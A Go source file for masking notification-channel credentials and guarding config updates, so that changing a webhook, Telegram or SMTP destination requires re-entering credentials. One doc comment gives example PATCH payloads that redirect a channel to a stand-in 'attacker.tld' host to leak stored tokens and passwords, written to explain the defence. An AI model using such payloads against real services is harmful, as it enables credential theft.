// SPDX-License-Identifier: AGPL-3.0-or-later

package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix marks masked values. API echoes replace credential values with
// this prefix, and an update that submits a prefixed value means "keep the
// stored original".
//
// A prefix rather than an empty string or a bare constant so it can carry a
// little recognition hint (see MaskedValue): the operator can tell which bot a
// field belongs to without pasting the secret again.
const MaskedPrefix = "__masked__"

// MaskedValue builds a masked value:
//
//	"__masked__"              value too short, no hint
//	"__masked__:…ab12cd"      last 6 bytes as the recognition hint
//
// Exactly six tail bytes is deliberate: the identifying part of a webhook
// address sits at the end (the WeCom key, the Feishu robot id) while the front
// is identical across bots and worth nothing. Six bytes cannot restore the
// credential but they let the operator recognize "that is my room".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether v is a masked value (an API echo left unmodified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of cfg with the channel's credential fields
// replaced by masked values.
//
// An unknown channel kind returns an empty map, not the original config:
// rather than show "config unavailable" in the UI than hand back content that
// may contain credentials when the type cannot be recognized. Non-credential
// fields pass through so the UI can still render them.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// A nested structure like headers is masked as one unit: per-subkey
		// decisions would need every channel to declare another set of rules,
		// far more complexity than the payoff.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination changed but
// the caller never took a stance on the credential fields". It is returned
// instead of silently passing or silently dropping, see PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys left unstated
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "The destination address (" + strings.Join(e.Changed, ", ") + ") changed. Re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") along with it: provide new values, or leave them empty to mark that credentials are no longer needed. " +
		"Existing credentials are only valid for the previous address, so reusing them hands them to the new address."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive
// "destination changed" case.
//
// It replaces a bare MergeConfig on the channel-update path, closing a tested,
// working path: destination (where messages go) and credentials (with what
// identity) are independent field sets, and MergeConfig keeps stored values
// for every key the caller does not mention. So anyone able to PATCH a channel
// only has to change the address and stay silent about credentials, and the
// server sends the stored real credentials to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → username and password after STARTTLS
//
// The path is completely silent, does not depend on redirects (so refusing
// cross-host hops does not stop it), and defeats this package's mask goal of
// never echoing credentials to the browser.
//
// Rule: when any destination key changes, the caller must state a position on
// every credential key:
//   - a new value → use it
//   - an explicit empty string → the field no longer needs credentials
//     (explicit clearing)
//   - the masked value sent back / the key absent → refuse
//
// The third case refuses too, because a masked value means "keep the old
// credential" and the old credential is only valid for the old address. No
// automatic credential dropping: for optional credential fields (webhook
// headers, email password) that would silently become "auth gone but the API
// says 200", harder to debug than an error. The operator re-pastes once.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("unregistered channel kind: %q", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// A masked literal nested inside a non-string credential value (the
	// webhook headers object, for instance) means the caller stuffed the
	// "keep the old value" sentinel inside a structure. MergeConfig only
	// treats a prefixed string as masked, so this shape would be stored as an
	// ordinary object and the literal "__masked__" would land in the
	// database, silently breaking auth later with no error anywhere. Refuse
	// instead.
	//
	// The check runs first: with no address change the function returns
	// early, and placing it later would cover only the "address changed"
	// path (the first version made exactly that mistake and the tests caught
	// it).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Collect destination keys that truly changed. A masked value means
	// "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged: merge normally (masked keeps stored, empty
		// clears, the rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: every credential key must be explicitly stated.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers refuses a mask sentinel nested inside a
// non-string structure.
//
// Masking assumes the whole value is a string. An object field like the
// webhook headers can only be masked wholesale (as the string "__masked__")
// or submitted wholesale; burying the sentinel inside the object expresses
// nothing and would be stored as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("the %s field contains the masking marker (%q). Leave the whole field empty to keep the existing value or submit the whole field as a new value; the marker cannot be embedded inside the struct",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares two config values for equivalence. JSON
// serialization handles type drift: a port submitted as a JSON number and the
// same port read back as float64 must not count as a change, or untouched
// saves would trigger the password re-entry prompt and operators would stop
// trusting the guard.
//
// "Empty" is normalized first: an empty string and an absent key are the same
// state in this config model, because MergeConfig treats an empty string as an
// explicit clear and deletes the key. Without normalization an optional
// destination field that stays blank (Telegram's base_url is the only one:
// blank means the official address) walks this path:
//
//	created with base_url:"" stored  → first save deletes the key
//	→ second save: incoming is "", stored lacks the key → judged "address changed"
//	→ credentials are masked values → 400 "destination changed, re-enter credentials"
//
// and every save after that fails until the user re-pastes the bot token they
// never changed.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value counts as empty. The
// criterion must match MergeConfig's clearing rule (strings.TrimSpace(s) ==
// "") exactly, otherwise one side deletes a key while the other still sees a
// value in the gap between them.
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming over stored, for channel config updates.
//
// Rules:
//   - an incoming key whose value is masked keeps the stored value (the user
//     did not change that field)
//   - an incoming key whose string value is empty deletes the key (explicit
//     clearing)
//   - every other key is overwritten
//   - keys in stored but not in incoming survive (partial update)
//
// Whether an empty string clears is a real decision: the frontend form
// submits unfilled fields as empty strings, and storing them as values would
// truly clear fields the user left blank to keep. Explicit clearing was chosen
// because clearing a misconfigured field needs some expression, and the UI has
// no way to distinguish "not provided" from "provided as empty".
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
